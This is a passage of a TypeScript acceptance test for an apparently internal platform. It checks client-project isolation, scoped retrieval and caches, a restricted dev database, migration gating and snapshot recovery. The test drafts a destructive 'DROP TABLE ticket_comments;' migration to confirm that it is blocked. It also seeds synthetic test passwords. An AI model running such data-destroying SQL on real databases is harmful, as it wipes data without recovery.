import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { SignJWT, jwtVerify } from "jose";
import { Pool } from "pg";
import { chromium } from "playwright-core";
import { z } from "zod";
import { dbQuery, getPgPool } from "../src/lib/db/pool";
import { ensureDatabaseSchema } from "../src/lib/db/schema";
import { getActiveEmployeeById } from "../src/lib/persistence/employeesRepo";
import {
  createConversation,
  getAuthorizedConversation,
} from "../src/lib/persistence/conversationsRepo";
import { retrieveAuthorizedDocumentPassages } from "../src/lib/documents/retrievalService";
import { selectMinimizedExamplesAndWeakness } from "../src/lib/improvement/exampleSelector";
import {
  assertNotSanctivaProductionDbUrl,
  DevDatabaseError,
  getDecryptedDevDbConnectionUrlForRuntime,
} from "../src/lib/coding/devDatabase";
import {
  assertSameProjectAndClientBoundary,
  CrossProjectBoundaryError,
  projectScopedCache,
} from "../src/lib/coding/projectIsolation";
import {
  auditWorkspaceDependenciesAndLicenses,
  DEPENDENCY_AUDIT_DISCLAIMER,
  maskKnownProjectSecrets,
  resolveProjectRuntimeEnvForSandbox,
} from "../src/lib/coding/secretsAndDeps";
import { scanWorkspaceAndDiffForSecrets } from "../src/lib/coding/gitDelivery";

const BASE_URL = process.env.VERIFY_BASE_URL || "http://127.0.0.1:3000";

function loadEnvOverrides() {
  for (const fname of [".env.development.local", ".env.local", ".env"]) {
    const envPath = path.resolve(process.cwd(), fname);
    if (!fs.existsSync(envPath)) continue;
    for (const rawLine of fs.readFileSync(envPath, "utf-8").split(/\r?\n/)) {
      const line = rawLine.trim();
      if (!line || line.startsWith("#")) continue;
      const eq = line.indexOf("=");
      if (eq > 0) {
        const k = line.slice(0, eq).trim();
        const v = line.slice(eq + 1).trim();
        if (k && !process.env[k]) process.env[k] = v;
      }
    }
  }
}

class DevClient {
  public cookie = "";
  private csrf = "";

  async login(
    employeeId: "dev-demo-admin" | "dev-demo-engineer" | "dev-demo-researcher"
  ) {
    const res = await fetch(`${BASE_URL}/api/auth/dev/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ employeeId }),
    });
    assert.equal(res.status, 200, `Login failed for ${employeeId}: ${res.status}`);
    const list =
      typeof res.headers.getSetCookie === "function"
        ? res.headers.getSetCookie()
        : [];
    const pairs: string[] = [];
    for (const raw of list) {
      const part = raw.split(";")[0]?.trim();
      if (!part) continue;
      pairs.push(part);
      if (part.startsWith("sanctiva_csrf=")) {
        this.csrf = decodeURIComponent(part.slice("sanctiva_csrf=".length));
      }
    }
    this.cookie = pairs.join("; ");
  }

  async json(pathname: string, init: RequestInit = {}) {
    const method = (init.method || "GET").toUpperCase();
    const headers = new Headers(init.headers || {});
    if (this.cookie) headers.set("Cookie", this.cookie);
    if (["POST", "PUT", "PATCH", "DELETE"].includes(method)) {
      headers.set("X-Sanctiva-CSRF", this.csrf);
      if (!(init.body instanceof FormData) && !headers.has("Content-Type")) {
        headers.set("Content-Type", "application/json");
      }
    }
    const res = await fetch(`${BASE_URL}${pathname}`, {
      ...init,
      method,
      headers,
    });
    const text = await res.text();
    let json: Record<string, unknown> = {};
    try {
      json = text ? (JSON.parse(text) as Record<string, unknown>) : {};
    } catch {
      json = { raw: text };
    }
    return { status: res.status, json, rawText: text };
  }
}

function findBrowserExecutable(): string | null {
  const candidates = [
    process.env.SANCTIVA_BROWSER_EXECUTABLE?.trim(),
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
    "C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe",
  ].filter((x): x is string => Boolean(x));
  for (const p of candidates) {
    if (fs.existsSync(p)) return p;
  }
  return null;
}

function hashScrypt(password: string): string {
  const salt = crypto.randomBytes(16).toString("hex");
  const hash = crypto.scryptSync(password, salt, 64).toString("hex");
  return `scrypt$${salt}$${hash}`;
}

function verifyScrypt(password: string, stored: string): boolean {
  const parts = stored.split("$");
  if (parts.length !== 3 || parts[0] !== "scrypt") return false;
  const derived = crypto.scryptSync(password, parts[1], 64);
  const expected = Buffer.from(parts[2], "hex");
  return derived.length === expected.length && crypto.timingSafeEqual(derived, expected);
}

/**
 * Starts an isolated synthetic HTTP server wired strictly to the project's
 * non-superuser PostgreSQL dev DB (`sanctiva_dev_*`) and separate JWT secret,
 * serving the Client Support Portal user journey for Playwright E2E acceptance.
 */
async function startSyntheticSupportPortalHarness(input: {
  port: number;
  devDbUrl: string;
  appSessionSecret: string;
  clientOrg: string;
}) {
  const portalPool = new Pool({ connectionString: input.devDbUrl, max: 5 });
  const signingKey = new TextEncoder().encode(input.appSessionSecret);
  const ISSUER = "urn:client-support-portal";
  const COOKIE_NAME = "support_portal_session";

  // Seed strictly synthetic portal accounts
  const accounts = [
    {
      id: "usr_cust_alice",
      email: "alice.customer@synthetic.example",
      displayName: "Alice Rivera (Customer)",
      role: "customer" as const,
      password: "Synthetic-Customer-Pass!1",
    },
    {
      id: "usr_cust_bob",
      email: "bob.customer@synthetic.example",
      displayName: "Bob Chen (Customer)",
      role: "customer" as const,
      password: "Synthetic-Customer-Pass!2",
    },
    {
      id: "usr_emp_dana",
      email: "dana.support@synthetic.example",
      displayName: "Dana Patel (Employee)",
      role: "employee" as const,
      password: "Synthetic-Support-Pass!1",
    },
    {
      id: "usr_admin_morgan",
      email: "morgan.admin@synthetic.example",
      displayName: "Morgan Lee (Admin)",
      role: "admin" as const,
      password: "Synthetic-Admin-Pass!1",
    },
  ];

  for (const a of accounts) {
    await portalPool.query(
      `INSERT INTO portal_users (id, email, display_name, role, password_hash)
       VALUES ($1, $2, $3, $4, $5)
       ON CONFLICT (id) DO NOTHING`,
      [a.id, a.email, a.displayName, a.role, hashScrypt(a.password)]
    );
  }

  const readJsonBody = async (req: http.IncomingMessage) => {
    const chunks: Buffer[] = [];
    for await (const c of req) chunks.push(Buffer.from(c));
    const raw = Buffer.concat(chunks).toString("utf-8");
    return raw ? JSON.parse(raw) : {};
  };

  const getSessionFromReq = async (req: http.IncomingMessage) => {
    const rawCookie = req.headers.cookie || "";
    const parts = rawCookie.split(";").map((s) => s.trim());
    const found = parts.find((p) => p.startsWith(`${COOKIE_NAME}=`));
    if (!found) return null;
    const tok = decodeURIComponent(found.slice(COOKIE_NAME.length + 1));
    try {
      const { payload } = await jwtVerify(tok, signingKey, { issuer: ISSUER });
      const role = payload.role;
      if (
        typeof payload.sub !== "string" ||
        typeof payload.email !== "string" ||
        (role !== "customer" && role !== "employee" && role !== "admin")
      ) {
        return null;
      }
      return {
        userId: payload.sub,
        email: payload.email,
        displayName: String(payload.displayName ?? payload.email),
        role,
      };
    } catch {
      return null;
    }
  };

  const sendJson = (
    res: http.ServerResponse,
    status: number,
    data: unknown,
    extraHeaders?: Record<string, string>
  ) => {
    res.writeHead(status, {
      "Content-Type": "application/json",
      "Cache-Control": "no-store",
      ...(extraHeaders ?? {}),
    });
    res.end(JSON.stringify(data));
  };

  const CreateTicketZod = z.object({
    title: z.string().trim().min(3).max(140),
    description: z.string().trim().min(5).max(4000),
    priority: z.enum(["low", "medium", "high", "urgent"]).default("medium"),
  });

  const server = http.createServer(async (req, res) => {
    const reqUrl = new URL(req.url || "/", `http://127.0.0.1:${input.port}`);
    const pathname = reqUrl.pathname;
    const method = (req.method || "GET").toUpperCase();

    try {
      if (method === "GET" && pathname === "/api/health") {
        await portalPool.query("SELECT 1");
        return sendJson(res, 200, {
          ok: true,
          service: "client-support-portal",
          clientOrg: input.clientOrg,
          dbConnected: true,
        });
      }

      if (method === "POST" && pathname === "/api/auth/login") {
        const body = (await readJsonBody(req)) as {
          email?: string;
          password?: string;
        };
        const uRes = await portalPool.query<{
          id: string;
          email: string;
          display_name: string;
          role: "customer" | "employee" | "admin";
          password_hash: string;
        }>(
          `SELECT id, email, display_name, role, password_hash FROM portal_users WHERE LOWER(email) = LOWER($1)`,
          [body.email ?? ""]
        );
        const user = uRes.rows[0];
        if (!user || !verifyScrypt(String(body.password ?? ""), user.password_hash)) {
          return sendJson(res, 401, { error: "Invalid credentials." });
        }
        const token = await new SignJWT({
          email: user.email,
          displayName: user.display_name,
          role: user.role,
        })
          .setProtectedHeader({ alg: "HS256" })
          .setSubject(user.id)
          .setIssuer(ISSUER)
          .setIssuedAt()
          .setExpirationTime("4h")
          .sign(signingKey);

        return sendJson(
          res,
          200,
          {
            user: {
              id: user.id,
              email: user.email,
              displayName: user.display_name,
              role: user.role,
            },
          },
          {
            "Set-Cookie": `${COOKIE_NAME}=${encodeURIComponent(token)}; HttpOnly; Path=/; SameSite=Lax`,
          }
        );
      }

      if (method === "POST" && pathname === "/api/auth/logout") {
        return sendJson(
          res,
          200,
          { ok: true },
          { "Set-Cookie": `${COOKIE_NAME}=; HttpOnly; Path=/; Max-Age=0` }
        );
      }

      if (method === "GET" && pathname === "/api/tickets") {
        const sess = await getSessionFromReq(req);
        if (!sess) return sendJson(res, 401, { error: "Unauthorized" });
        const rows =
          sess.role === "customer"
            ? await portalPool.query(
                `SELECT id, owner_user_id, title, description, priority, status, created_at, updated_at
                 FROM support_tickets WHERE owner_user_id = $1 ORDER BY created_at DESC`,
                [sess.userId]
              )
            : await portalPool.query(
                `SELECT id, owner_user_id, title, description, priority, status, internal_notes, created_at, updated_at
                 FROM support_tickets ORDER BY created_at DESC`
              );
        return sendJson(res, 200, { tickets: rows.rows });
      }

      if (method === "POST" && pathname === "/api/tickets") {
        const sess = await getSessionFromReq(req);
        if (!sess) return sendJson(res, 401, { error: "Unauthorized" });
        const parsed = CreateTicketZod.safeParse(await readJsonBody(req));
        if (!parsed.success) {
          return sendJson(res, 400, { error: "Validation error", issues: parsed.error.issues });
        }
        const id = `tkt_${crypto.randomUUID().replace(/-/g, "").slice(0, 12)}`;
        const created = await portalPool.query(
          `INSERT INTO support_tickets (id, owner_user_id, title, description, priority, status)
           VALUES ($1,$2,$3,$4,$5,'open')
           RETURNING id, owner_user_id, title, description, priority, status, created_at, updated_at`,
          [id, sess.userId, parsed.data.title, parsed.data.description, parsed.data.priority]
        );
        return sendJson(res, 201, { ticket: created.rows[0] });
      }

      if (pathname.startsWith("/api/tickets/")) {
        const sess = await getSessionFromReq(req);
        if (!sess) return sendJson(res, 401, { error: "Unauthorized" });
        const id = decodeURIComponent(pathname.slice("/api/tickets/".length));
        const resT = await portalPool.query(`SELECT * FROM support_tickets WHERE id = $1`, [id]);
        const ticket = resT.rows[0];
        if (!ticket) return sendJson(res, 404, { error: "Ticket not found" });
        if (sess.role === "customer" && ticket.owner_user_id !== sess.userId) {
          return sendJson(res, 403, { error: "Forbidden: cross-user ticket access denied." });
        }

        if (method === "GET") {
          if (sess.role === "customer") {
            const { internal_notes: _omitted, ...pub } = ticket;
            return sendJson(res, 200, { ticket: pub });
          }
          return sendJson(res, 200, { ticket });
        }

        if (method === "PATCH") {
          const body = (await readJsonBody(req)) as {
            status?: string;
            title?: string;
            internalNotes?: string;
          };
          if (sess.role === "customer" && body.internalNotes !== undefined) {
            return sendJson(res, 403, { error: "Forbidden: customers cannot edit internal notes." });
          }
          const updated = await portalPool.query(
            `UPDATE support_tickets
             SET status = COALESCE($2, status),
                 title = COALESCE($3, title),
                 internal_notes = CASE WHEN $4::boolean THEN $5 ELSE internal_notes END,
                 updated_at = NOW()
             WHERE id = $1 RETURNING *`,
            [
              id,
              body.status ?? null,
              body.title ?? null,
              sess.role !== "customer" && body.internalNotes !== undefined,
              body.internalNotes ?? null,
            ]
          );
          return sendJson(res, 200, { ticket: updated.rows[0] });
        }
      }

      if (method === "GET" && pathname === "/api/admin/overview") {
        const sess = await getSessionFromReq(req);
        if (!sess) return sendJson(res, 401, { error: "Unauthorized" });
        if (sess.role !== "admin") {
          return sendJson(res, 403, { error: "Forbidden: admin role required." });
        }
        const stats = await portalPool.query(
          `SELECT COUNT(*)::int AS total_tickets,
                  COUNT(*) FILTER (WHERE status = 'open')::int AS open_tickets,
                  COUNT(*) FILTER (WHERE status = 'resolved')::int AS resolved_tickets
           FROM support_tickets`
        );
        return sendJson(res, 200, { summary: stats.rows[0] });
      }

      if (method === "GET" && pathname === "/") {
        res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
        res.end(`<!doctype html>
<html>
<head><meta charset="utf-8"><title>Client Support Portal (${input.clientOrg})</title></head>
<body style="font-family:system-ui;background:#080c14;color:#e2e8f0;padding:24px;max-width:840px;margin:auto">
  <h1>Client Support Portal — ${input.clientOrg}</h1>
  <div id="auth-box" style="margin-bottom:16px;padding:12px;border:1px solid #334155;border-radius:8px">
    <input id="email" value="alice.customer@synthetic.example" style="padding:6px;width:260px" />
    <input id="password" type="password" value="Synthetic-Customer-Pass!1" style="padding:6px;width:200px" />
    <button id="btn-login" onclick="doLogin()">Sign In</button>
    <span id="whoami" style="margin-left:10px;color:#38bdf8">Signed out</span>
  </div>
  <div id="create-box" style="margin-bottom:16px;padding:12px;border:1px solid #334155;border-radius:8px">
    <input id="tkt-title" placeholder="Ticket title" style="padding:6px;width:260px" />
    <input id="tkt-desc" placeholder="Ticket description" style="padding:6px;width:300px" />
    <button id="btn-create" onclick="createTicket()">Submit Ticket</button>
    <button id="btn-admin-check" onclick="checkAdmin()" style="margin-left:8px">Check Admin Route</button>
    <div id="status-msg" style="margin-top:8px;color:#fbbf24"></div>
  </div>
  <h2>My Support Tickets (PostgreSQL Persisted)</h2>
  <ul id="ticket-list"></ul>
<script>
async function doLogin() {
  const email = document.getElementById('email').value;
  const password = document.getElementById('password').value;
  const res = await fetch('/api/auth/login', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ email, password })
  });
  const j = await res.json();
  if (!res.ok) { document.getElementById('status-msg').textContent = j.error; return; }
  document.getElementById('whoami').textContent = j.user.displayName + ' [' + j.user.role + ']';
  await loadTickets();
}
async function loadTickets() {
  const res = await fetch('/api/tickets');
  if (!res.ok) return;
  const j = await res.json();
  const ul = document.getElementById('ticket-list');
  ul.innerHTML = '';
  for (const t of j.tickets) {
    const li = document.createElement('li');
    li.textContent = t.id + ' | ' + t.status + ' | ' + t.title;
    ul.appendChild(li);
  }
}
async function createTicket() {
  const title = document.getElementById('tkt-title').value;
  const description = document.getElementById('tkt-desc').value;
  const res = await fetch('/api/tickets', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ title, description, priority: 'high' })
  });
  const j = await res.json();
  document.getElementById('status-msg').textContent = res.ok ? 'Created ' + j.ticket.id : j.error;
  await loadTickets();
}
async function checkAdmin() {
  const res = await fetch('/api/admin/overview');
  const j = await res.json();
  document.getElementById('status-msg').textContent = 'Admin check HTTP ' + res.status + ': ' + (j.error || 'OK');
}
window.onload = () => loadTickets();
</script>
</body></html>`);
        return;
      }

      sendJson(res, 404, { error: "Not found" });
    } catch (err) {
      sendJson(res, 500, {
        error: err instanceof Error ? err.message : "Internal server error",
      });
    }
  });

  await new Promise<void>((resolve) => server.listen(input.port, "127.0.0.1", resolve));
  return {
    baseUrl: `http://127.0.0.1:${input.port}`,
    close: async () => {
      await new Promise<void>((resolve) => server.close(() => resolve()));
      await portalPool.end();
    },
  };
}

async function main() {
  loadEnvOverrides();
  await ensureDatabaseSchema();

  const admin = new DevClient();
  const ramesh = new DevClient();
  await admin.login("dev-demo-admin");
  await ramesh.login("dev-demo-engineer");

  const adminEmployee = await getActiveEmployeeById("dev-demo-admin");
  const rameshEmployee = await getActiveEmployeeById("dev-demo-engineer");
  assert.ok(adminEmployee && rameshEmployee);

  let projAcmeId = "";
  let projBetaId = "";
  let projInternalId = "";
  let codingJobId = "";
  let devDbName = "";
  let devRoleName = "";
  const cleanupDocIds: string[] = [];
  const cleanupConvIds: string[] = [];
  const cleanupTaskIds: string[] = [];
  const cleanupSnapDirs: string[] = [];
  let portalHarness: Awaited<ReturnType<typeof startSyntheticSupportPortalHarness>> | null = null;
  let badDepTempDir = "";

  try {
    console.log("=== 13A: Project Boundaries, Cross-Client Exclusion, RAG, Memory & Caches ===");

    // Client projects cannot use shared visibility
    const sharedClientAttempt = await admin.json("/api/projects", {
      method: "POST",
      body: JSON.stringify({
        name: "Invalid Shared Client Project",
        organizationType: "client",
        clientOrgName: "Acme Financial",
        visibility: "shared",
      }),
    });
    assert.equal(sharedClientAttempt.status, 400, "Client projects must reject shared visibility.");

    const acmeRes = await admin.json("/api/projects", {
      method: "POST",
      body: JSON.stringify({
        name: "Acme Support Portal",
        description: "Isolated client support portal for Acme Financial",
        organizationType: "client",
        clientOrgName: "Acme Financial",
        visibility: "private",
      }),
    });
    assert.equal(acmeRes.status, 201);
    const acmeProj = acmeRes.json.project as { id: string; clientOrgId: string; organizationType: string };
    projAcmeId = acmeProj.id;
    assert.equal(acmeProj.organizationType, "client");
    assert.equal(acmeProj.clientOrgId, "acme-financial");

    const betaRes = await admin.json("/api/projects", {
      method: "POST",
      body: JSON.stringify({
        name: "Beta Healthcare Portal",
        description: "Client project for Beta Health",
        organizationType: "client",
        clientOrgName: "Beta Health",
        visibility: "private",
      }),
    });
    assert.equal(betaRes.status, 201);
    projBetaId = (betaRes.json.project as { id: string }).id;

    const internalRes = await admin.json("/api/projects", {
      method: "POST",
      body: JSON.stringify({
        name: "Sanctiva Internal Ops",
        description: "Internal Sanctiva operations app",
        organizationType: "internal",
        visibility: "private",
      }),
    });
    assert.equal(internalRes.status, 201);
    const internalProj = internalRes.json.project as { id: string; organizationType: string; clientOrgId: string };
    projInternalId = internalProj.id;
    assert.equal(internalProj.organizationType, "internal");
    assert.equal(internalProj.clientOrgId, "sanctiva-internal");

    // Cross-project boundary enforcement rejects spoofed model/client Org IDs
    await assert.rejects(
      () =>
        assertSameProjectAndClientBoundary({
          actor: adminEmployee,
          expectedProjectId: projAcmeId,
          expectedClientOrgId: "acme-financial",
          suppliedClientOrgId: "beta-health",
          contextLabel: "phase13-spoof-check",
        }),
      CrossProjectBoundaryError
    );

    // Cross-employee denial across dev-db, secrets, conversations
    assert.equal((await ramesh.json(`/api/projects/${projAcmeId}/dev-db`)).status, 403);
    assert.equal((await ramesh.json(`/api/projects/${projAcmeId}/secrets`)).status, 403);
    assert.equal(
      (
        await ramesh.json("/api/conversations", {
          method: "POST",
          body: JSON.stringify({ title: "Unauthorized Proj Conv", projectId: projAcmeId }),
        })
      ).status,
      403
    );

    // Cross-project conversation boundary
    const acmeConv = await createConversation(adminEmployee, {
      title: "Acme Scoped Thread",
      projectId: projAcmeId,
    });
    cleanupConvIds.push(acmeConv.id);
    const crossConvCheck = await getAuthorizedConversation(
      adminEmployee,
      acmeConv.id,
      "read",
      projBetaId
    );
    assert.equal(crossConvCheck.ok, false);
    if (!crossConvCheck.ok) {
      assert.equal(crossConvCheck.status, 403);
    }

    // Project & client-scoped cache isolation
    projectScopedCache.set(
      {
        actorId: adminEmployee.id,
        projectId: projAcmeId,
        clientOrgId: "acme-financial",
        policyDigest: "p1",
        key: "schema-summary",
      },
      { text: "ACME_ONLY_SECRET_SUMMARY" }
    );
    assert.equal(
      projectScopedCache.get({
        actorId: adminEmployee.id,
        projectId: projBetaId,
        clientOrgId: "beta-health",
        policyDigest: "p1",
        key: "schema-summary",
      }),
      null,
      "Cross-client cache lookup must never hit."
    );
    assert.equal(
      projectScopedCache.get({
        actorId: adminEmployee.id,
        projectId: projAcmeId,
        clientOrgId: "acme-financial",
        policyDigest: "p2-changed",
        key: "schema-summary",
      }),
      null,
      "Changed access policy digest must invalidate cache entry."
    );

    // Client documents isolated in real upload -> worker -> Qdrant RAG AND excluded from unscoped enterprise KB
    const uploadProjDoc = async (projId: string, fname: string, content: string): Promise<string> => {
      const form = new FormData();
      form.set("projectId", projId);
      form.set("visibility", "private");
      form.set("title", fname);
      form.set("file", new File([content], fname, { type: "text/plain" }));
      const up = await admin.json("/api/documents", { method: "POST", body: form });
      assert.equal(up.status, 201, `Upload failed for ${fname}: ${up.rawText}`);
      const dId = (up.json.document as { id: string }).id;
      cleanupDocIds.push(dId);
      // Poll up to 40s for worker:documents to extract, embed (:8081), and index into Qdrant (:6333)
      let indexed = false;
      for (let i = 0; i < 80; i += 1) {
        const listRes = await admin.json(`/api/documents?projectId=${encodeURIComponent(projId)}`);
        const docs = (listRes.json.documents as Array<{ id: string; status: string }>) ?? [];
        const match = docs.find((d) => d.id === dId);
        if (match?.status === "indexed") {
          indexed = true;
          break;
        }
        assert.notEqual(match?.status, "failed", `Document ${dId} failed indexing.`);
        await new Promise((r) => setTimeout(r, 500));
      }
      assert.equal(indexed, true, `Timed out waiting for document ${dId} (${fname}) to finish indexing.`);
      return dId;
    };

    const docAcmeId = await uploadProjDoc(
      projAcmeId,
      "acme-sla-policy.txt",
      "Acme Financial SLA requires 2h ticket response for Gold tier and dedicated audit logs."
    );
    const docBetaId = await uploadProjDoc(
      projBetaId,
      "beta-phi-standard.txt",
      "Beta Health PHI encryption standard uses internal HSM keys and strict medical SLA compliance."
    );

    // Cross-employee upload to Acme project must be denied
    const unauthUpForm = new FormData();
    unauthUpForm.set("projectId", projAcmeId);
    unauthUpForm.set("file", new File(["nope"], "nope.txt", { type: "text/plain" }));
    assert.equal((await ramesh.json("/api/documents", { method: "POST", body: unauthUpForm })).status, 403);

    const acmeRag = await retrieveAuthorizedDocumentPassages({
      actor: adminEmployee,
      query: "SLA response encryption Gold tier",
      projectId: projAcmeId,
      topK: 5,
      minScore: 0.1,
    });
    assert.ok(acmeRag.passages.some((p) => p.documentId === docAcmeId), "Expected indexed Acme document in project-scoped RAG.");
    assert.ok(!acmeRag.passages.some((p) => p.documentId === docBetaId), "Beta doc leaked into Acme retrieval!");

    const enterpriseRag = await retrieveAuthorizedDocumentPassages({
      actor: adminEmployee,
      query: "Acme Financial Beta Health Gold tier HSM",
      topK: 10,
      minScore: 0.1,
    });
    assert.ok(
      !enterpriseRag.passages.some((p) => p.documentId === docAcmeId || p.documentId === docBetaId),
      "Client project documents must not leak into unscoped enterprise retrieval."
    );

    // Improvement loop exclusion for client projects
    const clientTaskId = `tsk_p13_cli_${crypto.randomBytes(4).toString("hex")}`;
    cleanupTaskIds.push(clientTaskId);
    await dbQuery(
      `INSERT INTO tasks (
        id, owner_id, project_id, title, description, assigned_agent, status,
        visibility, execution_mode
      ) VALUES ($1,$2,$3,'Client Task','CLIENT_SECRET_TERM do not reuse','developer','failed','private','manual')`,
      [clientTaskId, adminEmployee.id, projAcmeId]
    );
    const impSelection = await selectMinimizedExamplesAndWeakness({
      targetPromptRole: "developer",
    });
    const impSerialized = JSON.stringify(impSelection);
    assert.ok(
      !impSerialized.includes(clientTaskId) && !impSerialized.includes("CLIENT_SECRET_TERM"),
      "Client project tasks must be strictly excluded from improvement examples and weakness summaries."
    );
    console.log("PASS 13A: Project boundaries, cross-client RAG, memory, cache, and improvement exclusion verified.");

    console.log("=== 13C: Isolated PostgreSQL Dev DB, Restricted Role, Migrations & Recovery ===");
    const provRes = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "provision" }),
    });
    assert.equal(provRes.status, 200);
    const devDbMeta = provRes.json.devDb as {
      dbName: string;
      dbRole: string;
      status: string;
    };
    devDbName = devDbMeta.dbName;
    devRoleName = devDbMeta.dbRole;
    assert.ok(devDbName.startsWith("sanctiva_dev_"));
    assert.ok(devRoleName.startsWith("sdev_role_"));

    // Assert production DB connection URL is blocked
    assert.throws(
      () => assertNotSanctivaProductionDbUrl(process.env.DATABASE_URL!),
      DevDatabaseError
    );

    // Runtime dev DB URL verification + real PostgreSQL cross-database denial!
    const runtimeDb = await getDecryptedDevDbConnectionUrlForRuntime(projAcmeId);
    assert.ok(runtimeDb && runtimeDb.dbName === devDbName);
    const prodAttemptUrl = new URL(runtimeDb.connectionUrl);
    prodAttemptUrl.pathname = "/sanctiva";
    const deniedProdPool = new Pool({ connectionString: prodAttemptUrl.toString(), max: 1 });
    let crossDbRejected = false;
    try {
      await deniedProdPool.query("SELECT 1");
    } catch (pgErr) {
      const msg = pgErr instanceof Error ? pgErr.message : String(pgErr);
      if (/permission denied/i.test(msg)) crossDbRejected = true;
    } finally {
      await deniedProdPool.end();
    }
    assert.equal(crossDbRejected, true, "Restricted dev DB role MUST receive PostgreSQL permission denied on Sanctiva control-plane DB.");

    // Create coding job for full-stack Client Support Portal in Acme client project
    const cjobRes = await admin.json("/api/coding/jobs", {
      method: "POST",
      body: JSON.stringify({
        projectId: projAcmeId,
        prompt:
          "Build a full-stack Client Support Portal web application with login, customer, employee, admin roles, ticket create/read/update, PostgreSQL persistence, and setup documentation.",
        clientOrg: "Acme Financial",
      }),
    });
    assert.equal(cjobRes.status, 201);
    codingJobId = (cjobRes.json.job as { id: string }).id;

    // Wait briefly for worker or trigger workspace/migration verification
    for (let i = 0; i < 15; i += 1) {
      await new Promise((r) => setTimeout(r, 1500));
      const st = await admin.json(`/api/coding/jobs/${codingJobId}`);
      const job = st.json.job as { state: string };
      if (job.state === "awaiting_review" || job.state === "failed" || job.state === "preview_ready" || job.state === "completed") {
        break;
      }
    }

    // Check migration list or draft migration 001 if worker hasn't reached nodePrepareWorkspace yet
    let dbStateRes = await admin.json(`/api/projects/${projAcmeId}/dev-db`);
    let migs = dbStateRes.json.migrations as Array<{ id: string; version: number; dryRunPassed: boolean; status: string; reversibilityAssessment: string }>;
    if (!migs || migs.length === 0) {
      const { getClientSupportPortalInitialMigrationSql } = await import("../src/lib/coding/clientSupportPortalTemplate");
      const m1 = getClientSupportPortalInitialMigrationSql();
      await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
        method: "POST",
        body: JSON.stringify({ action: "draft_migration", version: 1, ...m1 }),
      });
      dbStateRes = await admin.json(`/api/projects/${projAcmeId}/dev-db`);
      migs = dbStateRes.json.migrations as typeof migs;
    }
    assert.ok(migs.length >= 1);
    const mig1 = migs[0];
    assert.equal(mig1.reversibilityAssessment, "safely_reversible");

    // Apply BEFORE dry-run must be blocked 409
    const earlyApply = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "apply_migration", migrationId: mig1.id }),
    });
    assert.equal(earlyApply.status, 409);

    // Disposable scratch DB dry-run
    const dryRes = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "dry_run_migration", migrationId: mig1.id }),
    });
    assert.equal(dryRes.status, 200);
    assert.equal((dryRes.json.migration as { dryRunPassed: boolean }).dryRunPassed, true);

    // Apply migration to isolated dev DB
    const applyRes = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "apply_migration", migrationId: mig1.id }),
    });
    assert.equal(applyRes.status, 200);
    assert.equal((applyRes.json.migration as { status: string }).status, "applied");

    // Destructive migration detection (v2 DROP TABLE with no sqlDown -> irreversible + blocks without override)
    const destrDraft = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({
        action: "draft_migration",
        version: 2,
        title: "Drop ticket_comments",
        sqlUp: "DROP TABLE ticket_comments;",
        sqlDown: null,
      }),
    });
    assert.equal(destrDraft.status, 201);
    const mig2 = destrDraft.json.migration as {
      id: string;
      reversibilityAssessment: string;
      destructiveOps: Array<{ kind: string }>;
    };
    assert.equal(mig2.reversibilityAssessment, "irreversible");
    assert.ok(mig2.destructiveOps.some((o) => o.kind === "DROP_TABLE"));

    await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "dry_run_migration", migrationId: mig2.id }),
    });
    const destrBlocked = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "apply_migration", migrationId: mig2.id }),
    });
    assert.equal(destrBlocked.status, 409);
    assert.equal(destrBlocked.json.requiresDestructiveConfirmation, true);

    // Snapshot & Recovery on isolated PostgreSQL dev DB
    cleanupSnapDirs.push(path.resolve(process.cwd(), "data", "dev-db-snapshots", projAcmeId));
    const isolatedPool = new Pool({ connectionString: runtimeDb.connectionUrl, max: 2 });
    await isolatedPool.query(
      `INSERT INTO portal_users (id, email, display_name, role, password_hash)
       VALUES ('usr_snap_test', 'snap@synthetic.example', 'Snapshot Sentinel', 'customer', 'scrypt$00$00')
       ON CONFLICT (id) DO NOTHING`
    );
    const snapCreate = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "snapshot_create" }),
    });
    assert.equal(snapCreate.status, 201);
    await isolatedPool.query(`DELETE FROM portal_users WHERE id = 'usr_snap_test'`);
    const gone = await isolatedPool.query(`SELECT id FROM portal_users WHERE id = 'usr_snap_test'`);
    assert.equal(gone.rowCount, 0);

    const snapRestore = await admin.json(`/api/projects/${projAcmeId}/dev-db`, {
      method: "POST",
      body: JSON.stringify({ action: "snapshot_restore" }),
    });
    assert.equal(snapRestore.status, 200);
    const back = await isolatedPool.query(`SELECT id FROM portal_users WHERE id = 'usr_snap_test'`);
    assert.equal(back.rowCount, 1, "Dev DB snapshot restore must recover deleted rows.");
    await isolatedPool.end();
    console.log("PASS 13C: Isolated PostgreSQL dev DB, restricted role denial, dry-run, destructive gate & snapshot recovery passed.");

    console.log("=== 13D: Scoped Secret References, Leakage Guards & Dependency/License Audit ===");
    assert.equal(
      (
        await admin.json(`/api/projects/${projAcmeId}/secrets`, {
          method: "POST",
          body: JSON.stringify({ envKey: "NEXT_PUBLIC_BAD_KEY", secretValue: "exposed-in-ui" }),
        })
      ).status,
      400,
      "NEXT_PUBLIC_ keys must be rejected."
    );
    assert.equal(
      (
        await admin.json(`/api/projects/${projAcmeId}/secrets`, {
          method: "POST",
